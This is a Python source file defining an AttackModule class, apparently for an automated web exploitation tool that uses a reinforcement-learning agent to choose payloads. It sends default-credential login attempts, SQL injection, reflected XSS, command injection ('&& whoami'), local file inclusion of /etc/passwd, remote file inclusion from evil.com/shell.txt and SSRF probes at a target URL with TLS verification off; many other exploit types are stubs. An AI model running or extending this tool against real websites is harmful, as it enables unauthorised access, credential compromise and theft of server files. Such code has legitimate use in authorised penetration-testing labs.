import requests
import json
import os
from urllib.parse import urlparse
from reinforcement_learning import DeepRLAgent

class AttackModule:
    def __init__(self, url, vulnerabilities):
        self.url = url
        self.vulnerabilities = vulnerabilities
        # Load payloads.json
        payloads_path = os.path.join(os.path.dirname(__file__), "datasets", "payloads.json")
        with open(payloads_path, "r") as f:
            self.payloads = json.load(f)
        # RL agent setup
        self.feature_list = [
            'php', 'login_form', 'admin_panel', 'index', 'config', 'upload', 'debug', 'api', 'token', 'jwt', 'xss', 'sql', 'cmd', 'file', 'include', 'csrf', 'ssrf', 'lfi', 'rfi', 'sqli', 'xss', 'exec', 'brute', 'csrf', 'fi', 'sqli_blind', 'upload', 'xss_r', 'xss_s', 'about', 'instructions', 'security', 'setup', 'db', 'backup', 'robots', 'sitemap', 'docs', 'readme', 'changelog', 'phpinfo', 'ids_log', 'test', 'root', 'administrator', 'user', 'password', 'admin', 'env', 'git', 'config', 'wp', 'wp-config', 'index.php', 'login.php', 'setup.php', 'security.php', 'about.php', 'instructions.php', 'ids_log.php', 'phpinfo.php', 'csrf.php', 'exec.php', 'fi.php', 'sqli.php', 'sqli_blind.php', 'upload.php', 'xss_r.php', 'xss_s.php'
        ]
        all_payloads = set()
        for plist in self.payloads.values():
            all_payloads.update(plist)
        if not all_payloads:
            all_payloads = set(['FUZZ', "' OR 1=1--", '<script>alert(1)</script>', '&& whoami', '../../etc/passwd'])
        self.rl_agent = DeepRLAgent(num_payloads=len(all_payloads), feature_list=self.feature_list)
        self.all_payloads_list = list(all_payloads)

    def extract_app_features(self, url):
        parsed = urlparse(url)
        features = [parsed.path]
        # Add more logic as needed
        return features

    def run_attacks(self):
        results = []
        for vuln in self.vulnerabilities:
            result = self.attempt_exploit(vuln)
            results.append({**vuln, "exploit_result": result})
        return results

    def attempt_exploit(self, vuln):
        vtype = vuln['type'].lower()
        if "default credentials" in vtype:
            return self.default_credentials_exploit(vuln)
        elif "sensitive file exposure" in vtype:
            return self.sensitive_file_exposure_exploit(vuln)
        elif "missing security header" in vtype:
            return self.security_header_exploit(vuln)
        elif "information disclosure" in vtype:
            return self.information_disclosure_exploit(vuln)
        elif "sql injection" in vtype:
            return self.rl_sql_injection_exploit(vuln)
        elif "cross-site scripting" in vtype or "xss" in vtype:
            return self.rl_xss_exploit(vuln)
        elif "command injection" in vtype:
            return self.rl_command_injection_exploit(vuln)
        elif "local file inclusion" in vtype or "lfi" in vtype:
            return self.lfi_exploit(vuln)
        elif "remote file inclusion" in vtype or "rfi" in vtype:
            return self.rfi_exploit(vuln)
        elif "ssrf" in vtype and "dns" in vtype:
            return self.ssrf_dns_exploit(vuln)
        elif "ssrf" in vtype:
            return self.ssrf_exploit(vuln)
        elif "cors misconfiguration" in vtype or "cors" in vtype:
            return self.cors_exploit(vuln)
        elif "api key" in vtype:
            return self.api_key_exploit(vuln)
        elif "jwt token" in vtype or "jwt exposure" in vtype:
            return self.jwt_exploit(vuln)
        elif "jwt none" in vtype:
            return self.jwt_none_alg_exploit(vuln)
        elif "directory listing" in vtype:
            return self.directory_listing_exploit(vuln)
        elif "cors with credentials" in vtype:
            return self.cors_credentials_exploit(vuln)
        elif "open redirect" in vtype:
            return self.open_redirect_exploit(vuln)
        elif "file upload" in vtype:
            return self.file_upload_exploit(vuln)
        elif "xxe" in vtype and "ftp" in vtype:
            return self.xxe_ftp_exploit(vuln)
        elif "xxe" in vtype and "oob" in vtype:
            return self.xxe_oob_exploit(vuln)
        elif "xxe" in vtype or "xml external entity" in vtype:
            return self.xxe_exploit(vuln)
        elif "csrf token leak" in vtype:
            return self.csrf_token_leak_exploit(vuln)
        elif "csrf" in vtype or "cross-site request forgery" in vtype:
            return self.csrf_exploit(vuln)
        elif "host header attack" in vtype:
            return self.host_header_attack_exploit(vuln)
        elif "host header" in vtype:
            return self.host_header_injection_exploit(vuln)
        elif "user agent attack" in vtype:
            return self.user_agent_attack_exploit(vuln)
        elif "http request smuggling" in vtype:
            return self.http_request_smuggling_exploit(vuln)
        elif "dom-based xss" in vtype or "xxs dom" in vtype:
            return self.dom_xss_exploit(vuln)
        elif "jsonp callback" in vtype:
            return self.jsonp_callback_exploit(vuln)
        elif "ldap injection" in vtype:
            return self.ldap_injection_exploit(vuln)
        elif "xml injection" in vtype:
            return self.xml_injection_exploit(vuln)
        elif "webdav" in vtype:
            return self.webdav_exploit(vuln)
        elif "clickjacking" in vtype:
            return self.clickjacking_exploit(vuln)
        elif "bypass 403" in vtype:
            return self.bypass_403_exploit(vuln)
        elif "file inclusion" in vtype and "null byte" in vtype:
            return self.file_inclusion_null_byte_exploit(vuln)
        elif "open bucket" in vtype or "cloud storage" in vtype:
            return self.open_bucket_exploit(vuln)
        elif "unrestricted file download" in vtype:
            return self.unrestricted_file_download_exploit(vuln)
        elif "idor" in vtype or "insecure direct object reference" in vtype:
            return self.idor_exploit(vuln)
        elif "race condition" in vtype:
            return self.race_condition_exploit(vuln)
        elif "business logic" in vtype:
            return self.business_logic_exploit(vuln)
        elif "session fixation" in vtype:
            return self.session_fixation_exploit(vuln)
        elif "cache poisoning" in vtype:
            return self.cache_poisoning_exploit(vuln)
        elif "ssti" in vtype or "server-side template injection" in vtype:
            return self.ssti_exploit(vuln)
        elif "csp bypass" in vtype:
            return self.csp_bypass_exploit(vuln)
        # Add more as needed...
        return "No exploit implemented for this type."

    def default_credentials_exploit(self, vuln):
        default_creds = [
            ('admin', 'admin'),
            ('admin', 'password'),
            ('root', 'root'),
            ('admin', ''),
            ('administrator', 'admin'),
            ('test', 'test')
        ]
        login_url = self.url
        for username, password in default_creds:
            try:
                resp = requests.get(login_url, auth=(username, password), timeout=10, verify=False)
                if resp.status_code == 200 and ("logout" in resp.text.lower() or "dashboard" in resp.text.lower()):
                    return f"Exploit successful: Default credentials {username}:{password} worked"
            except Exception as e:
                continue
        return "Exploit attempted, default credentials did not work"

    def sensitive_file_exposure_exploit(self, vuln):
        file_path = vuln.get('details', '').split(':')[-1].strip()
        if not file_path.startswith('/'):
            file_path = '/' + file_path
        try:
            resp = requests.get(self.url.rstrip('/') + file_path, timeout=10, verify=False)
            if resp.status_code == 200 and len(resp.text) > 20:
                return f"Exploit successful: Able to access {file_path}, content length {len(resp.text)}"
            else:
                return f"Exploit attempted, could not access {file_path} or file empty"
        except Exception as e:
            return f"Exploit failed: {e}"

    def security_header_exploit(self, vuln):
        header = vuln.get('type', '').replace('Missing Security Header: ', '')
        try:
            resp = requests.head(self.url, timeout=10, verify=False)
            if header not in resp.headers:
                return f"Exploit successful: {header} header is missing"
            else:
                return f"Exploit attempted, {header} header is present"
        except Exception as e:
            return f"Exploit failed: {e}"

    def information_disclosure_exploit(self, vuln):
        try:
            resp = requests.get(self.url, timeout=10, verify=False)
            keywords = ["error", "debug", "stack trace", "exception"]
            if any(k in resp.text.lower() for k in keywords):
                return "Exploit successful: Information disclosure found in response"
            else:
                return "Exploit attempted, no sensitive info found"
        except Exception as e:
            return f"Exploit failed: {e}"

    # RL-based SQLi exploit
    def rl_sql_injection_exploit(self, vuln):
        app_features = self.extract_app_features(self.url)
        state_vector = self.rl_agent.state_to_vector(app_features)
        possible_payloads = self.payloads.get("sql_injection", ["' OR 1=1--"])
        selected_payload = self.rl_agent.select_payload(state_vector, possible_payloads)
        try:
            resp = requests.get(self.url, params={'id': selected_payload}, timeout=10, verify=False)
            if "sql" in resp.text.lower() or "error" in resp.text.lower():
                self.rl_agent.update(state_vector, possible_payloads.index(selected_payload), 1, state_vector)
                return f"RL Exploit successful: SQL error in response with payload: {selected_payload}"
            else:
                self.rl_agent.update(state_vector, possible_payloads.index(selected_payload), 0, state_vector)
        except Exception as e:
            self.rl_agent.update(state_vector, possible_payloads.index(selected_payload), 0, state_vector)
        return "RL Exploit attempted, no error detected with any payload"

    # RL-based XSS exploit
    def rl_xss_exploit(self, vuln):
        app_features = self.extract_app_features(self.url)
        state_vector = self.rl_agent.state_to_vector(app_features)
        possible_payloads = self.payloads.get("xss", ["<script>alert(1)</script>"])
        selected_payload = self.rl_agent.select_payload(state_vector, possible_payloads)
        try:
            resp = requests.get(self.url, params={'q': selected_payload}, timeout=10, verify=False)
            if selected_payload in resp.text:
                self.rl_agent.update(state_vector, possible_payloads.index(selected_payload), 1, state_vector)
                return f"RL Exploit successful: Payload reflected in response: {selected_payload}"
            else:
                self.rl_agent.update(state_vector, possible_payloads.index(selected_payload), 0, state_vector)
        except Exception as e:
            self.rl_agent.update(state_vector, possible_payloads.index(selected_payload), 0, state_vector)
        return "RL Exploit attempted, payloads not reflected"

    # RL-based Command Injection exploit
    def rl_command_injection_exploit(self, vuln):
        app_features = self.extract_app_features(self.url)
        state_vector = self.rl_agent.state_to_vector(app_features)
        possible_payloads = self.payloads.get("command_injection", ["&& whoami"])
        selected_payload = self.rl_agent.select_payload(state_vector, possible_payloads)
        try:
            resp = requests.get(self.url, params={'cmd': selected_payload}, timeout=10, verify=False)
            command_output_signatures = ["root", "uid=", "command not found", "bash", "sh", "uid"]
            if any(sig in resp.text.lower() for sig in command_output_signatures):
                self.rl_agent.update(state_vector, possible_payloads.index(selected_payload), 1, state_vector)
                return f"RL Exploit successful: Command output detected with payload: {selected_payload}"
            else:
                self.rl_agent.update(state_vector, possible_payloads.index(selected_payload), 0, state_vector)
        except Exception as e:
            self.rl_agent.update(state_vector, possible_payloads.index(selected_payload), 0, state_vector)
        return "RL Exploit attempted, no command output detected with any payload"

    def lfi_exploit(self, vuln):
        param = vuln.get('parameter', 'file')
        payloads = self.payloads.get("lfi", ["../../etc/passwd"])
        for payload in payloads:
            try:
                resp = requests.get(self.url, params={param: payload}, timeout=10, verify=False)
                lfi_signatures = ["root:x:0:0:", "etc/passwd", "root:", "daemon:", "bin/bash"]
                if any(sig in resp.text.lower() for sig in lfi_signatures):
                    return f"Exploit successful: /etc/passwd contents found with payload: {payload}"
            except Exception as e:
                continue
        return "Exploit attempted, no sensitive file contents detected with any payload"

    def rfi_exploit(self, vuln):
        param = vuln.get('parameter', 'url')
        payloads = self.payloads.get("rfi", ["http://evil.com/shell.txt"])
        for payload in payloads:
            try:
                resp = requests.get(self.url, params={param: payload}, timeout=10, verify=False)
                rfi_signatures = ["evil", "shell", "remote file", "included"]
                if any(sig in resp.text.lower() for sig in rfi_signatures):
                    return f"Exploit successful: Remote file included with payload: {payload}"
            except Exception as e:
                continue
        return "Exploit attempted, no remote file inclusion detected with any payload"

    def ssrf_exploit(self, vuln):
        param = vuln.get('parameter', 'url')
        payloads = self.payloads.get("ssrf", ["http://127.0.0.1:80"])
        for payload in payloads:
            try:
                resp = requests.get(self.url, params={param: payload}, timeout=10, verify=False)
                if "localhost" in resp.text or "127.0.0.1" in resp.text:
                    return f"Exploit successful: SSRF response detected with payload: {payload}"
            except Exception as e:
                continue
        return "Exploit attempted, no SSRF evidence with any payload"

    # --- STUBS FOR ALL OTHER EXPLOIT METHODS ---
    def ssrf_dns_exploit(self, vuln):
        return "SSRF DNS exploitation not implemented."

    def cors_exploit(self, vuln):
        return "CORS exploitation not implemented."

    def jwt_exploit(self, vuln):
        return "JWT exploitation not implemented."

    def api_key_exploit(self, vuln):
        return "API Key exploitation not implemented."

    def jwt_none_alg_exploit(self, vuln):
        return "JWT None Algorithm exploitation not implemented."

    def directory_listing_exploit(self, vuln):
        return "Directory listing exploitation not implemented."

    def cors_credentials_exploit(self, vuln):
        return "CORS with credentials exploitation not implemented."

    def open_redirect_exploit(self, vuln):
        return "Open redirect exploitation not implemented."

    def file_upload_exploit(self, vuln):
        return "File upload exploitation not implemented."

    def xxe_ftp_exploit(self, vuln):
        return "XXE FTP exploitation not implemented."

    def xxe_oob_exploit(self, vuln):
        return "XXE OOB exploitation not implemented."

    def xxe_exploit(self, vuln):
        return "XXE exploitation not implemented."

    def csrf_token_leak_exploit(self, vuln):
        return "CSRF token leak exploitation not implemented."

    def csrf_exploit(self, vuln):
        return "CSRF exploitation not implemented."

    def host_header_attack_exploit(self, vuln):
        return "Host header attack exploitation not implemented."

    def host_header_injection_exploit(self, vuln):
        return "Host header injection exploitation not implemented."

    def user_agent_attack_exploit(self, vuln):
        return "User agent attack exploitation not implemented."

    def http_request_smuggling_exploit(self, vuln):
        return "HTTP request smuggling exploitation not implemented."

    def dom_xss_exploit(self, vuln):
        return "DOM-based XSS exploitation not implemented."

    def jsonp_callback_exploit(self, vuln):
        return "JSONP callback exploitation not implemented."

    def ldap_injection_exploit(self, vuln):
        return "LDAP injection exploitation not implemented."

    def xml_injection_exploit(self, vuln):
        return "XML injection exploitation not implemented."

    def webdav_exploit(self, vuln):
        return "WebDAV exploitation not implemented."

    def clickjacking_exploit(self, vuln):
        return "Clickjacking exploitation not implemented."

    def bypass_403_exploit(self, vuln):
        return "403 bypass exploitation not implemented."

    def file_inclusion_null_byte_exploit(self, vuln):
        return "File inclusion via null byte exploitation not implemented."

    def open_bucket_exploit(self, vuln):
        return "Open bucket/cloud storage exploitation not implemented."

    def unrestricted_file_download_exploit(self, vuln):
        return "Unrestricted file download exploitation not implemented."

    def idor_exploit(self, vuln):
        return "IDOR exploitation not implemented."

    def race_condition_exploit(self, vuln):
        return "Race condition exploitation not implemented."

    def business_logic_exploit(self, vuln):
        return "Business logic exploitation not implemented."

    def session_fixation_exploit(self, vuln):
        return "Session fixation exploitation not implemented."

    def cache_poisoning_exploit(self, vuln):
        return "Cache poisoning exploitation not implemented."

    def ssti_exploit(self, vuln):
        return "SSTI exploitation not implemented."

    def csp_bypass_exploit(self, vuln):
        return "CSP bypass exploitation not implemented."